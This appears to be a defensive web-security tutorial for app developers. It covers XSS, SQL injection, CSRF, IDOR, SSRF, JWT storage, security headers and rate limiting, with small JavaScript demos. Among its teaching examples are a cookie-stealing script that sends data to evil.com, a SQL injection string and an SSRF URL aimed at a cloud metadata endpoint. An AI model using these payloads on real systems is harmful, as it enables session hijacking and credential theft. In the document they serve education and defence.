# Web Security: Defend Your App

> **Security is not a feature; it's a baseline requirement.** If you build a web app, people will try to hack it. You must understand how attackers think to defend your users' data.

---

## Chapter 1 — The Hacker Mindset & OWASP

Hackers don't use magic. They look for assumptions you made and break them. 
- ### Try It — See XSS in Action (Safe Demo)

```js
// This demonstrates how XSS works — in a sandboxed iframe
function safeRender(html) {
  // In a real app, never do this! This is for demonstration.
  var box = document.getElementById("demo-box");
  box.innerHTML = html;
}

// Try changing this input to see what happens:
var userInput = "Hello, <strong>World</strong>!";
safeRender(userInput);
console.log("Safe rendering of:", userInput);

// Try uncommenting the dangerous version below:
// var attackInput = "<img src=x onerror='alert(\"XSS\")'>";
// safeRender(attackInput);
// console.log("If 'alert' fires, XSS is possible!");

// The CORRECT way: use textContent instead of innerHTML
var text = document.getElementById("demo-text");
text.textContent = "Always use textContent (or React's JSX) — not innerHTML with user data";
```

You assumed they would type a name in the input? They typed code.
- You assumed only admins would click the delete button? They bypassed the UI and sent a raw HTTP request.

The **OWASP Top 10** is a consensus document detailing the most critical web application security risks. We will cover the most common ones.

---

## Chapter 2 — The Big Three: XSS, SQLi, CSRF

### 1. Cross-Site Scripting (XSS)

XSS happens when you allow user input to be rendered as HTML/JavaScript in another user's browser.

**The Attack:**
An attacker posts a comment on your blog:
`<script>fetch('http://evil.com/steal?cookie=' + document.cookie)</script>`
If you render this comment directly to the page, every user who reads the comment will execute that script, sending their session cookie to the hacker.

**The Defense:**
- **Sanitize Input/Output:** Never trust user input. Use libraries like `DOMPurify` to strip out dangerous tags before rendering HTML.
- **Frameworks help:** Modern frameworks like React escape variables automatically. `{user.comment}` will render as plain text, not code. You have to explicitly use `dangerouslySetInnerHTML` to be vulnerable.

### Try It — SQL Injection Simulator

```js
// Shows how SQL injection works — and how prepared statements fix it
var database = [
  { email: "admin@site.com", password: "s3cret", role: "admin" },
  { email: "user@site.com", password: "pass123", role: "user" }
];

function unsafeLogin(email, password) {
  // This simulates: SELECT * FROM users WHERE email='...' AND password='...'
  console.log("Query: SELECT * FROM users WHERE email='" + email + "' AND password='" + password + "'");
  var user = database.find(function(u) { return u.email === email && u.password === password; });
  if (user) console.log("✅ Logged in as:", user.email, "Role:", user.role);
  else console.log("❌ Login failed");
  return user;
}

function safeLogin(email, password) {
  // Prepared statement — email and password are treated as DATA, not SQL
  console.log("Query: SELECT * FROM users WHERE email=$1 AND password=$2");
  console.log("Parameters:", email, password);
  var user = database.find(function(u) { return u.email === email && u.password === password; });
  if (user) console.log("✅ Logged in as:", user.email, "Role:", user.role);
  else console.log("❌ Login failed");
  return user;
}

console.log("=== Unsafe Login (Try SQL Injection!) ===");
unsafeLogin("admin@site.com", "' OR '1'='1");  // Injects SQL!

console.log("\n=== Safe Login (Prepared Statement) ===");
safeLogin("admin@site.com", "' OR '1'='1");  // Password treated as literal string
```

### 2. SQL Injection (SQLi)

SQLi happens when you concatenate user input directly into a database query.

**The Attack:**
```javascript
// BAD CODE
const query = `SELECT * FROM users WHERE email = '${req.body.email}' AND password = '${req.body.password}'`;
db.execute(query);
```
If the attacker types `' OR '1'='1` as their password, the query becomes:
`SELECT * FROM users WHERE email = 'admin' AND password = '' OR '1'='1'`
Since `1=1` is true, the attacker logs in without knowing the password!

**The Defense:**
- **Prepared Statements (Parameterized Queries):** Never concatenate strings. Tell the database exactly what is a parameter.
```javascript
// GOOD CODE
const query = `SELECT * FROM users WHERE email = $1 AND password = $2`;
db.execute(query, [req.body.email, req.body.password]); // The DB treats these as literal strings, not executable SQL
```
- **Use an ORM:** Prisma/Sequelize handle parameterization automatically.

### 3. Cross-Site Request Forgery (CSRF)

CSRF tricks a victim's browser into executing an unwanted action on a site where they are authenticated.

**The Attack:**
You are logged into your bank. An attacker tricks you into clicking a link to `http://evil.com`. On that page, there is a hidden form that submits a POST request to `http://yourbank.com/transfer?amount=1000&to=Attacker`. Because you are logged into the bank, your browser automatically includes your bank cookies, and the transfer goes through!

**The Defense:**
- **Anti-CSRF Tokens:** The server generates a unique token for every form. The form must submit the token. The attacker on `evil.com` cannot read the token from your bank page.
- **SameSite Cookies:** Set your cookies to `SameSite=Lax` or `Strict` so the browser refuses to send them if the request originates from a different domain.

---

## Chapter 3 — Advanced Vulnerabilities

### Try It — IDOR Check

```js
// Demonstrates Insecure Direct Object Reference
var users = [
  { id: 1, name: "Alice", email: "alice@private.com", role: "user" },
  { id: 2, name: "Bob", email: "bob@private.com", role: "user" },
  { id: 3, name: "Admin", email: "admin@system.com", role: "admin" }
];

var currentUser = { id: 1, name: "Alice", role: "user" };

function viewProfile(requestedId) {
  console.log("Current user:", currentUser.name, "(ID:", currentUser.id, ")");
  console.log("Requested profile ID:", requestedId);

  // ❌ BAD: No authorization check!
  var profile = users.find(function(u) { return u.id === requestedId; });
  if (profile) console.log("❌ INSECURE: Showing", profile.name, "'s private data:", profile.email);

  // ✅ GOOD: Check authorization
  if (requestedId !== currentUser.id && currentUser.role !== "admin") {
    console.log("✅ SECURE: Access denied — you can only view your own profile");
  } else {
    console.log("✅ Authorized access granted");
  }
}

console.log("=== IDOR Attack Simulation ===");
viewProfile(2);  // Alice tries to view Bob's profile
```

### IDOR (Insecure Direct Object Reference)

IDOR happens when you check authentication (are they logged in?) but fail to check authorization (do they own this specific resource?).

**The Attack:**
An attacker logs in and sees their profile URL is `site.com/profile?id=45`. They change it to `site.com/profile?id=46` and suddenly they are viewing (or editing) someone else's private data!

**The Defense:**
Always check ownership on the backend.
```javascript
// Inside the /profile/:id route
if (req.user.id !== req.params.id && req.user.role !== 'admin') {
  return res.status(403).send("Forbidden");
}
```

### SSRF (Server-Side Request Forgery)

SSRF happens when an application fetches a URL provided by the user. 

**The Attack:**
Your app has a feature to "Download image from URL". The attacker provides the URL `http://169.254.169.254/latest/meta-data/` (the AWS internal metadata API). Your server fetches it and returns the cloud server's internal IAM credentials to the attacker!

**The Defense:**
- Validate all URLs against a strict allowlist.
- Block requests to internal/private IP ranges (127.0.0.1, 192.168.x.x, 169.254.x.x).

---

## Chapter 4 — Secrets and Auth Storage

### Hardcoded Secrets
If you put an API key, database password, or JWT secret directly in your code, it will end up on GitHub. 
**Defense:** Always use Environment Variables (`.env`) and add `.env` to `.gitignore`.

### Insecure JWT Storage
JSON Web Tokens (JWTs) are used for authentication. Where do you store them on the frontend?
- **Local Storage:** Very vulnerable to XSS. If a hacker runs a script on your page, they can read `localStorage.getItem('token')` and steal the session.
- **HttpOnly Cookies:** The safest place. If a cookie is marked `HttpOnly`, JavaScript cannot read it. It prevents XSS token theft completely (though you must defend against CSRF).

### JWT Security Checklist
```javascript
// ✅ DO this:
// 1. Use short expiry (15 min access token, 7 day refresh token)
// 2. Store access token in HttpOnly cookie
// 3. Store refresh token in separate HttpOnly cookie
// 4. Validate `aud`, `iss`, `exp` claims server-side
// 5. Rotate refresh tokens on each use

// ❌ DON'T do this:
// 1. Store JWT in localStorage (XSS reads it instantly)
// 2. Use expiry > 24 hours without refresh mechanism
// 3. Fail to validate the signature (attacker forges their own)
// 4. Include sensitive data (SSN, password hash) in the payload
```

---

## Chapter 5 — Security Headers & Hardening

Your app can be configured securely, but if your HTTP headers are wrong, browsers won't enforce the security. These headers are the first line of defense.

### The Essential Headers

```text
Strict-Transport-Security: max-age=63072000; includeSubDomains
    Forces HTTPS-only connections. Even if a user types http://,
    the browser upgrades to https:// automatically.

Content-Security-Policy: default-src 'self'; script-src 'self' https://apis.example.com
    Determines which sources are allowed to load resources.
    Blocks injected scripts, inline event handlers, and eval().

X-Content-Type-Options: nosniff
    Prevents MIME-type sniffing. Browser won't treat a .jpg as
    executable JavaScript even if the server mislabels it.

X-Frame-Options: DENY
    Prevents clickjacking — your site can't be embedded in a
    <frame> or <iframe> on another domain.

Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Lax
    HttpOnly prevents JS access. Secure ensures HTTPS-only.
    SameSite prevents CSRF by not sending cookies cross-origin.
```

### Try It — Security Header Checker

```js
// Simulate what a security scanner checks when it
// examines your production server's response headers
var serverHeaders = {
  "Strict-Transport-Security": "max-age=63072000",
  "Content-Security-Policy": "default-src 'self'",
  "X-Content-Type-Options": "nosniff",
  "X-Frame-Options": "DENY",
  "Set-Cookie": "session=abc; HttpOnly; Secure; SameSite=Lax"
};

var checks = {
  "HSTS enabled":                     !!serverHeaders["Strict-Transport-Security"],
  "CSP set":                          !!serverHeaders["Content-Security-Policy"],
  "MIME sniffing blocked":            serverHeaders["X-Content-Type-Options"] === "nosniff",
  "Clickjacking protected":           serverHeaders["X-Frame-Options"] === "DENY",
  "Cookies HttpOnly+Secure+SameSite": /HttpOnly.*Secure.*SameSite/.test(serverHeaders["Set-Cookie"])
};

console.log("=== Security Header Scan ===");
var allPass = true;
Object.keys(checks).forEach(function(check) {
  var pass = checks[check];
  console.log(pass ? "✅" : "❌", check);
  if (!pass) allPass = false;
});
console.log(allPass ? "\n✅ All headers set properly" : "\n❌ Some headers missing — fix before deployment");
```

> **Real-world impact:** In 2022, a major cybersecurity firm reported that over 60% of the top 1000 websites were missing at least one critical security header. Adding these headers takes 10 minutes and blocks entire categories of attacks.

---

## Chapter 6 — Rate Limiting & Brute Force Protection

Attackers don't always exploit code vulnerabilities — sometimes they just try every password until one works. Rate limiting is your defense.

### The Problem: Brute Force

```javascript
// Without protection, an attacker can try thousands of passwords per minute:
// POST /login  "admin:password1" → 401
// POST /login  "admin:password2" → 401
// POST /login  "admin:password3" → 401
// ... (10,000 attempts later)
// POST /login  "admin:qwerty123" → 200! Account compromised.
```

### Rate Limiting Strategies

```javascript
// 1. IP-based throttling (basic)
function ipRateLimit(req) {
  var key = "rl:" + req.ip;
  var count = redis.get(key) || 0;
  if (count > 10) return { blocked: true, reason: "Too many requests" };
  redis.setex(key, 60, count + 1); // 10 requests per minute
  return { blocked: false };
}

// 2. Account-based lockout (better)
function accountLockout(req) {
  var attempts = db.get("attempts:" + req.body.email) || 0;
  if (attempts >= 5) {
    return { blocked: true, reason: "Account locked for 15 min" };
  }
  db.setex("attempts:" + req.body.email, 900, attempts + 1);
  return { blocked: false };
}

// 3. Combined (best — both IP AND account)
// This prevents one attacker from trying many accounts via one IP,
// and also prevents many attackers trying ONE account from many IPs.
```

### Try It — Rate Limit Simulator

```js
// See how rate limiting stops brute force attacks
var attempts = {};
var LOCKOUT = 5;

function tryLogin(email, password) {
  attempts[email] = (attempts[email] || 0) + 1;

  if (attempts[email] > LOCKOUT) {
    console.log("🔒 BLOCKED:", email, "— too many attempts");
    return false;
  }

  // Simulate wrong password
  if (password !== "correct") {
    console.log("❌ Wrong password for", email, "(attempt", attempts[email] + "/" + LOCKOUT + ")");
    return false;
  }

  console.log("✅ Login success for", email);
  return true;
}

console.log("=== Brute Force Attempt ===");
for (var i = 1; i <= 7; i++) {
  tryLogin("admin@example.com", "guess" + i);
}
```

---

## Summary: Your Security Checklist

| Vulnerability | Prevention | Priority |
|--------------|------------|----------|
| XSS | Escape output, use framework-safe rendering, CSP header | 🔴 Critical |
| SQL Injection | Parameterized queries / prepared statements | 🔴 Critical |
| CSRF | Anti-CSRF tokens, SameSite cookies | 🔴 Critical |
| IDOR | Authorization check (not just authentication) | 🔴 Critical |
| SSRF | URL allowlist, block private IP ranges | 🟡 High |
| Hardcoded Secrets | Environment variables, secrets manager | 🟡 High |
| Insecure JWT Storage | HttpOnly cookies, short expiry | 🟡 High |
| Missing Security Headers | Add HSTS, CSP, XFO, XCTO | 🟡 High |
| Brute Force | Rate limiting, account lockout | 🟡 High |
| Debug Mode in Prod | `NODE_ENV=production`, disable stack traces | 🟢 Medium |
